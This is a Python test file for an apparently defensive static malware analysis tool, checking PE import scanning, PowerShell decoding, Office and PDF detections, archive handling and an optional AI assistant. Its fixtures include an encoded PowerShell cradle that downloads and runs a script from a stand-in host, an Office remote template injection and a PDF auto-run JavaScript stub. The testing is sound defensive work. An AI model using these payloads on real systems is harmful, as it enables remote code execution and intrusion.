"""Static malware analysis: works fully without AI (PE imports, Office, PDF, scripts, archives, scoring), the AI
analysis assistant is an optional add-on that never receives the file, and D3FEND mitigations for gaps."""
import base64
import io
import json
import struct
import zipfile

from artemis import d3fend, staticscan
from artemis.app import Api
from artemis.bundle import resource_path
from tests.test_ai_rules import FakeAI


def tiny_pe(imports=None, wx=True) -> bytes:
    """A small, valid PE32 with one section holding an import table (never runs; only for the parser)."""
    imports = imports or {"kernel32.dll": ["VirtualAllocEx", "WriteProcessMemory", "CreateRemoteThread"],
                          "advapi32.dll": ["RegSetValueExA"]}
    sec_va, sec_raw = 0x1000, 0x200
    body = bytearray(0x600)
    # layout inside the section: descriptors at 0, then names and thunks
    pos = 20 * (len(imports) + 1)

    def put(b: bytes) -> int:
        nonlocal pos
        o = pos
        body[o:o + len(b)] = b
        pos += len(b) + (len(b) % 2)
        return o
    desc = b""
    for dll, funcs in imports.items():
        name_off = put(dll.encode() + b"\x00")
        hints = [put(b"\x00\x00" + f.encode() + b"\x00") for f in funcs]
        pos += (-pos) % 4
        thunk = put(b"".join(struct.pack("<I", sec_va + h) for h in hints) + b"\x00\x00\x00\x00")
        desc += struct.pack("<IIIII", sec_va + thunk, 0, 0, sec_va + name_off, sec_va + thunk)
    body[0:len(desc)] = desc
    dos = bytearray(0x80)
    dos[0:2] = b"MZ"
    struct.pack_into("<I", dos, 0x3C, 0x80)
    coff = b"PE\x00\x00" + struct.pack("<HHIIIHH", 0x14C, 1, 1700000000, 0, 0, 224, 0x0102)
    opt = bytearray(224)
    struct.pack_into("<HBBIII", opt, 0, 0x10B, 14, 0, len(body), 0, 0)
    struct.pack_into("<I", opt, 16, sec_va)
    struct.pack_into("<I", opt, 28, 0x400000)
    struct.pack_into("<II", opt, 32, 0x1000, 0x200)
    struct.pack_into("<H", opt, 68, 2)
    struct.pack_into("<I", opt, 92, 16)
    struct.pack_into("<II", opt, 96 + 8, sec_va, len(desc))
    chars = 0x20000000 | 0x40000000 | (0x80000000 if wx else 0)
    sec = b".text\x00\x00\x00" + struct.pack("<IIIIIIHHI", len(body), sec_va, len(body), sec_raw, 0, 0, 0, 0, chars)
    head = bytes(dos) + coff + bytes(opt) + sec
    return head + b"\x00" * (sec_raw - len(head)) + bytes(body)


def titles(rec):
    return [f["title"] for f in rec["static"]["findings"]]


def test_pe_imports_injection_and_wx_section():
    rec = staticscan.analyze(tiny_pe(), "loader.exe")
    st = rec["static"]
    assert rec["sample"]["type"].startswith("Windows PE") or st["file_type"] == "pe"
    assert st["pe"]["machine"] == "x86" and st["pe"]["imphash"]
    assert "writeprocessmemory" in [f.lower() for f in st["imports"]["kernel32.dll"]]
    techs = {f["technique"] for f in st["findings"]}
    assert "T1055" in techs
    assert any("W+X" in t or "writable and executable" in t.lower() for t in titles(rec))
    assert st["score"] >= 25 and st["verdict"] != "No strong signs"
    assert "T1055" in rec["listed"] and st["pe"]["sections"][0]["write"]


def test_encoded_powershell_decoded_and_iocs():
    inner = "IEX (New-Object Net.WebClient).DownloadString('http://update-cdn.example-bad.top/a.ps1')"
    enc = base64.b64encode(inner.encode("utf-16-le")).decode()
    rec = staticscan.analyze(f"powershell -nop -w hidden -enc {enc}\r\n".encode(), "run.ps1")
    st = rec["static"]
    assert any("DownloadString" in d for d in st["decoded"])
    assert "http://update-cdn.example-bad.top/a.ps1" in rec["ioc_text"]
    assert st["verdict"] == "Likely malicious" and st["score"] >= 60


def test_office_template_injection_and_pdf_javascript():
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as z:
        z.writestr("[Content_Types].xml", "<Types/>")
        z.writestr("word/document.xml", "<w:document/>")
        z.writestr("word/_rels/settings.xml.rels",
                   '<Relationships><Relationship Id="r1" Type="http://schemas.openxmlformats.org/officeDocument/2006/'
                   'relationships/attachedTemplate" Target="http://203.0.113.50/t.dotm" TargetMode="External"/>'
                   '</Relationships>')
    rec = staticscan.analyze(buf.getvalue(), "invoice.docx")
    assert any("template injection" in t for t in titles(rec))
    assert "T1221" in {f["technique"] for f in rec["static"]["findings"]}
    pdf = b"%PDF-1.7\n1 0 obj << /OpenAction 2 0 R >> endobj\n2 0 obj << /S /JavaScript /JS (app.alert(1)) >> endobj\n%%EOF"
    rec = staticscan.analyze(pdf, "doc.pdf")
    assert any("JavaScript" in t for t in titles(rec))


def test_benign_text_scores_low():
    rec = staticscan.analyze(b"Meeting notes\nAgenda: budget, hiring, roadmap.\n" * 20, "notes.txt")
    assert rec["static"]["score"] < 25 and rec["static"]["verdict"].startswith("No strong signs")


def test_api_static_analysis_without_ai_then_optional_ai(tmp_path, monkeypatch):
    monkeypatch.delenv("ARTEMIS_ANTHROPIC_API_KEY", raising=False)
    sample = tmp_path / "loader.exe"
    sample.write_bytes(tiny_pe())
    api = Api(data_dir=tmp_path / "data", dialog=lambda kind, name="": [str(sample)] if kind == "open_many" else "")
    res = api.malware_analyze_files()
    assert "error" not in res, res
    rid = res["added"][0]["id"]
    assert rid.startswith("static:")
    rec = api.malware_get(rid, "splunk_spl")
    assert rec["static"]["findings"] and rec["source"] == "upload"
    # the hunt plan works without AI
    assert "error" not in api.hypothesis_build("splunk_spl", None, None, None, rid)
    # AI is an optional upgrade: without a key it says so and nothing else breaks
    assert api.ai_info()["ready"] is False
    assert "error" in api.ai_malware_analysis(rid)
    api.ai_settings({"provider": "anthropic"})
    api.ai_set_key("anthropic", "sk-ant-secret")
    f = FakeAI({"content": [{"type": "text", "text": "## Verdict\nMalicious loader."}], "stop_reason": "end_turn"})
    api._ai_opener = f
    out = api.ai_malware_analysis(rid, "Is this a loader?")
    assert out["markdown"].startswith("## Verdict")
    sent = json.loads(f.calls[0].data)["messages"][0]["content"]
    assert "WriteProcessMemory" in sent and "Is this a loader?" in sent
    assert "MZ" not in sent.split("<analysis>")[1][:20]  # findings only, never the raw file
    assert api.malware_ai_material(rid)["material"] in sent


def test_d3fend_map_and_gap_suggestions():
    idx = d3fend.load(resource_path("content"))
    assert len(idx["techniques"]) > 300 and len(idx["countermeasures"]) > 50
    names = [m["name"] for m in d3fend.for_technique(idx, "T1003.001")]
    assert names and all(m["url"].startswith("https://d3fend.mitre.org/") for m in d3fend.for_technique(idx, "T1110"))
    # a sub-technique the map lacks falls back to its parent
    assert d3fend.for_technique(idx, "T1110.999") == d3fend.for_technique(idx, "T1110")
    assert "error" in Api(data_dir=None).d3fend_open("D3-NOPE")


# ------------------------------------------------------------------ password-protected archives

ARCH = __import__("pathlib").Path(__file__).parent / "fixtures" / "malware" / "archives"


def test_archive_zipcrypto_and_aes_with_infected_and_own_password():
    from artemis import archive
    r = archive.open_archive((ARCH / "zc.zip").read_bytes(), "zc.zip")           # zip -P infected
    assert r["password"] == "infected" and r["members"][0][0] == "sample.exe"
    r = archive.open_archive((ARCH / "aes256.zip").read_bytes(), "aes256.zip")   # WinZip AES-256, deflated
    assert r["members"][0][0] == "dropper.exe" and len(r["members"][0][1]) == 1800
    assert r["members"][0][1].startswith(b"MZ fake sample")
    r = archive.open_archive((ARCH / "aes_stored.zip").read_bytes(), "x.zip", "s3cret")
    assert b"DownloadString" in r["members"][0][1]
    try:
        archive.open_archive((ARCH / "aes_stored.zip").read_bytes(), "x.zip", "wrong")
        raise AssertionError("wrong password accepted")
    except archive.PasswordError:
        pass
    try:
        archive.open_archive(b"not an archive", "a.zip")
        raise AssertionError
    except ValueError as e:
        assert "not a ZIP" in str(e)


def test_aes_matches_fips_197_vectors():
    from artemis.archive import _encrypt_block, _expand
    p = bytes.fromhex("00112233445566778899aabbccddeeff")
    assert _encrypt_block(_expand(bytes(range(16))), p).hex() == "69c4e0d86a7b0430d8cdb78070b4c55a"
    assert _encrypt_block(_expand(bytes(range(32))), p).hex() == "8ea2b7ca516745bfeafc49904b496089"


def test_seven_zip_needs_7zip_and_uses_it_when_present(tmp_path, monkeypatch):
    from artemis import archive
    seven = b"7z\xbc\xaf\x27\x1c" + b"\x00" * 30
    monkeypatch.setattr(archive, "seven_zip", lambda: "")
    try:
        archive.open_archive(seven, "s.7z")
        raise AssertionError
    except ValueError as e:
        assert "7-Zip" in str(e)
    calls = []

    class Res:
        returncode, stderr = 0, b""

    def runner(cmd, **kw):
        calls.append(cmd)
        out = [c for c in cmd if c.startswith("-o")][0][2:]
        if "-pinfected" in cmd:
            (__import__("pathlib").Path(out) / "payload.dll").write_bytes(tiny_pe())
        return Res()
    monkeypatch.setattr(archive, "seven_zip", lambda: "/usr/bin/7z")
    r = archive.open_archive(seven, "s.7z", "", runner)
    assert r["format"] == "7z" and r["password"] == "infected" and r["members"][0][0] == "payload.dll"


def test_api_archive_each_file_becomes_a_report_and_password_is_not_logged(tmp_path):
    picks = {"many": [str(ARCH / "aes_stored.zip")]}
    api = Api(data_dir=tmp_path / "data", dialog=lambda kind, name="": picks["many"] if kind == "open_many" else "")
    assert "error" in api.malware_analyze_archive("wrong-one")
    res = api.malware_analyze_archive("s3cret")
    assert "error" not in res, res
    rec = api.malware_get(res["added"][0]["id"], "splunk_spl")
    assert rec["static"]["archive"]["protected"] and rec["static"]["archive"]["format"] == "ZIP"
    assert "from aes_stored.zip" in rec["source_label"] and "http://x.example-bad.top/a" in "\n".join(rec.get("ioc_values") or []) + rec.get("iocs", "")
    assert "s3cret" not in (tmp_path / "data" / "audit.jsonl").read_text()
    assert "password-protected" in api.malware_ai_material(rec["id"])["material"]
    # a locked ZIP picked with "Analyze a file" is opened with the usual passwords
    picks["many"] = [str(ARCH / "zc.zip")]
    res = api.malware_analyze_files()
    assert res["added"][0]["title"] == "sample.exe"


def test_malware_analysis_report_carries_static_findings_and_ai_analysis(tmp_path, monkeypatch):
    monkeypatch.delenv("ARTEMIS_ANTHROPIC_API_KEY", raising=False)
    sample = tmp_path / "loader.exe"
    sample.write_bytes(tiny_pe())
    out = {}

    def dialog(kind, name=""):
        if kind == "open_many":
            return [str(sample)]
        out["path"] = str(tmp_path / name)
        return out["path"]
    api = Api(data_dir=tmp_path / "data", dialog=dialog)
    rid = api.malware_analyze_files()["added"][0]["id"]
    md = open(api.malware_report(rid, "splunk_spl", "md")["path"]).read()
    for want in ("Static analysis findings", "Imports APIs for process injection", "T1055", "Windows executable structure",
                 ".text", "Import hash", "kernel32.dll", "WriteProcessMemory", "Hunt plan"):
        assert want in md, want
    assert "AI analysis" not in md                                  # nothing about AI without it
    api.ai_settings({"provider": "anthropic"})
    api.ai_set_key("anthropic", "sk-ant-secret")
    api._ai_opener = FakeAI({"content": [{"type": "text", "text": "## Verdict\nA loader.\n\n- injects code\n```yara\nrule x { condition: true }\n```"}],
                             "stop_reason": "end_turn"})
    api.ai_malware_analysis(rid)
    md = open(api.malware_report(rid, "splunk_spl", "md")["path"]).read()
    assert "AI analysis" in md and "injects code" in md and "rule x" in md
    pdf = open(api.malware_report(rid, "splunk_spl", "pdf")["path"], "rb").read()
    assert pdf.startswith(b"%PDF") and len(pdf) > 5000
    # an archive sample's report names the archive
    api._dialog = lambda kind, name="": [str(ARCH / "aes_stored.zip")] if kind == "open_many" else str(tmp_path / name)
    arid = api.malware_analyze_archive("s3cret")["added"][0]["id"]
    md = open(api.malware_report(arid, None, "md")["path"]).read()
    assert "Delivered in the ZIP archive aes_stored.zip (password-protected)" in md
